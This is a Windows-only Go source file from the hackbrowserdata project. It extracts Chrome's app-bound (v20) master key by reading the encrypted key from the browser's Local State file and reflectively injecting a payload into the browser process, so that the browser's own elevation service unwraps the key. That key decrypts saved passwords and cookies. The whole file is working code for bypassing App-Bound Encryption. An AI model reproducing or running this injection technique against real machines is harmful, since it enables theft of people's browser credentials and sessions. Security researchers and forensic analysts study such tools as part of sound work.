//go:build windows

package masterkey

import (
	"encoding/base64"
	"encoding/binary"
	"errors"
	"fmt"
	"os"

	"github.com/tidwall/gjson"
	"golang.org/x/sys/windows"

	"github.com/moond4rk/hackbrowserdata/internal/abe/injector"
	"github.com/moond4rk/hackbrowserdata/internal/abe/payload"
	"github.com/moond4rk/hackbrowserdata/internal/log"
	"github.com/moond4rk/hackbrowserdata/internal/winapi"
)

const (
	envEncKeyB64 = "HBD_ABE_ENC_B64"
	envElevator  = "HBD_ABE_IDS"
)

var appbPrefix = []byte{'A', 'P', 'P', 'B'}

var errNoABEKey = errors.New("abe: Local State has no app_bound_encrypted_key")

// FindAppBoundKey finds the v20 key: it asks the browser's own elevation service to unwrap the app-bound key.
func FindAppBoundKey(localStatePath, executable string, executableFallbacks []string, elevator *ABEElevator) ([]byte, error) {
	// Non-ABE forks (Opera/Vivaldi/Yandex) carry no elevator; pre-v20 Chrome takes the errNoABEKey path below.
	if elevator == nil {
		return nil, errNotApplicable
	}

	encKey, err := loadEncryptedKey(localStatePath)
	if errors.Is(err, errNoABEKey) {
		return nil, errNotApplicable
	}
	if err != nil {
		return nil, err
	}

	packedElevator, err := packElevator(elevator)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	pl, err := payload.Get()
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	exePath, err := winapi.ExecutablePath(executable, executableFallbacks)
	if err != nil {
		return nil, fmt.Errorf("abe: %w", err)
	}

	env := map[string]string{
		envEncKeyB64: base64.StdEncoding.EncodeToString(encKey),
		envElevator:  base64.StdEncoding.EncodeToString(packedElevator),
	}

	inj := &injector.Reflective{}
	key, err := inj.Inject(exePath, pl, env)
	if err != nil {
		return nil, fmt.Errorf("abe: inject into %s: %w", exePath, err)
	}
	if len(key) != 32 {
		return nil, fmt.Errorf("abe: unexpected key length %d (want 32)", len(key))
	}
	log.Debugf("abe: retrieved %s master key via reflective injection", executable)
	return key, nil
}

func loadEncryptedKey(localStatePath string) ([]byte, error) {
	data, err := os.ReadFile(localStatePath)
	if err != nil {
		return nil, fmt.Errorf("abe: read Local State: %w", err)
	}

	raw := gjson.GetBytes(data, "os_crypt.app_bound_encrypted_key")
	if !raw.Exists() {
		return nil, errNoABEKey
	}

	decoded, err := base64.StdEncoding.DecodeString(raw.String())
	if err != nil {
		return nil, fmt.Errorf("abe: base64 decode: %w", err)
	}
	if len(decoded) <= len(appbPrefix) {
		return nil, fmt.Errorf("abe: encrypted key too short: %d bytes", len(decoded))
	}
	for i, b := range appbPrefix {
		if decoded[i] != b {
			return nil, fmt.Errorf("abe: unexpected prefix: got %q, want %q",
				decoded[:len(appbPrefix)], appbPrefix)
		}
	}
	return decoded[len(appbPrefix):], nil
}

// packElevator writes the HBD_ABE_IDS blob that ParseElevator in abe_extractor.c reads: slot, count, CLSID, IIDs.
func packElevator(e *ABEElevator) ([]byte, error) {
	clsid, err := windows.GUIDFromString(e.CLSID)
	if err != nil {
		return nil, fmt.Errorf("elevator CLSID %q: %w", e.CLSID, err)
	}
	if len(e.IIDs) == 0 {
		return nil, fmt.Errorf("elevator %q has no IIDs", e.CLSID)
	}
	blob := []byte{e.Slot, byte(len(e.IIDs))}
	blob = append(blob, guidBytes(clsid)...)
	for _, s := range e.IIDs {
		iid, err := windows.GUIDFromString(s)
		if err != nil {
			return nil, fmt.Errorf("elevator IID %q: %w", s, err)
		}
		blob = append(blob, guidBytes(iid)...)
	}
	return blob, nil
}

// guidBytes uses the in-memory GUID layout, so the payload copies it straight into a GUID.
func guidBytes(g windows.GUID) []byte {
	b := make([]byte, 16)
	binary.LittleEndian.PutUint32(b[0:], g.Data1)
	binary.LittleEndian.PutUint16(b[4:], g.Data2)
	binary.LittleEndian.PutUint16(b[6:], g.Data3)
	copy(b[8:], g.Data4[:])
	return b
}
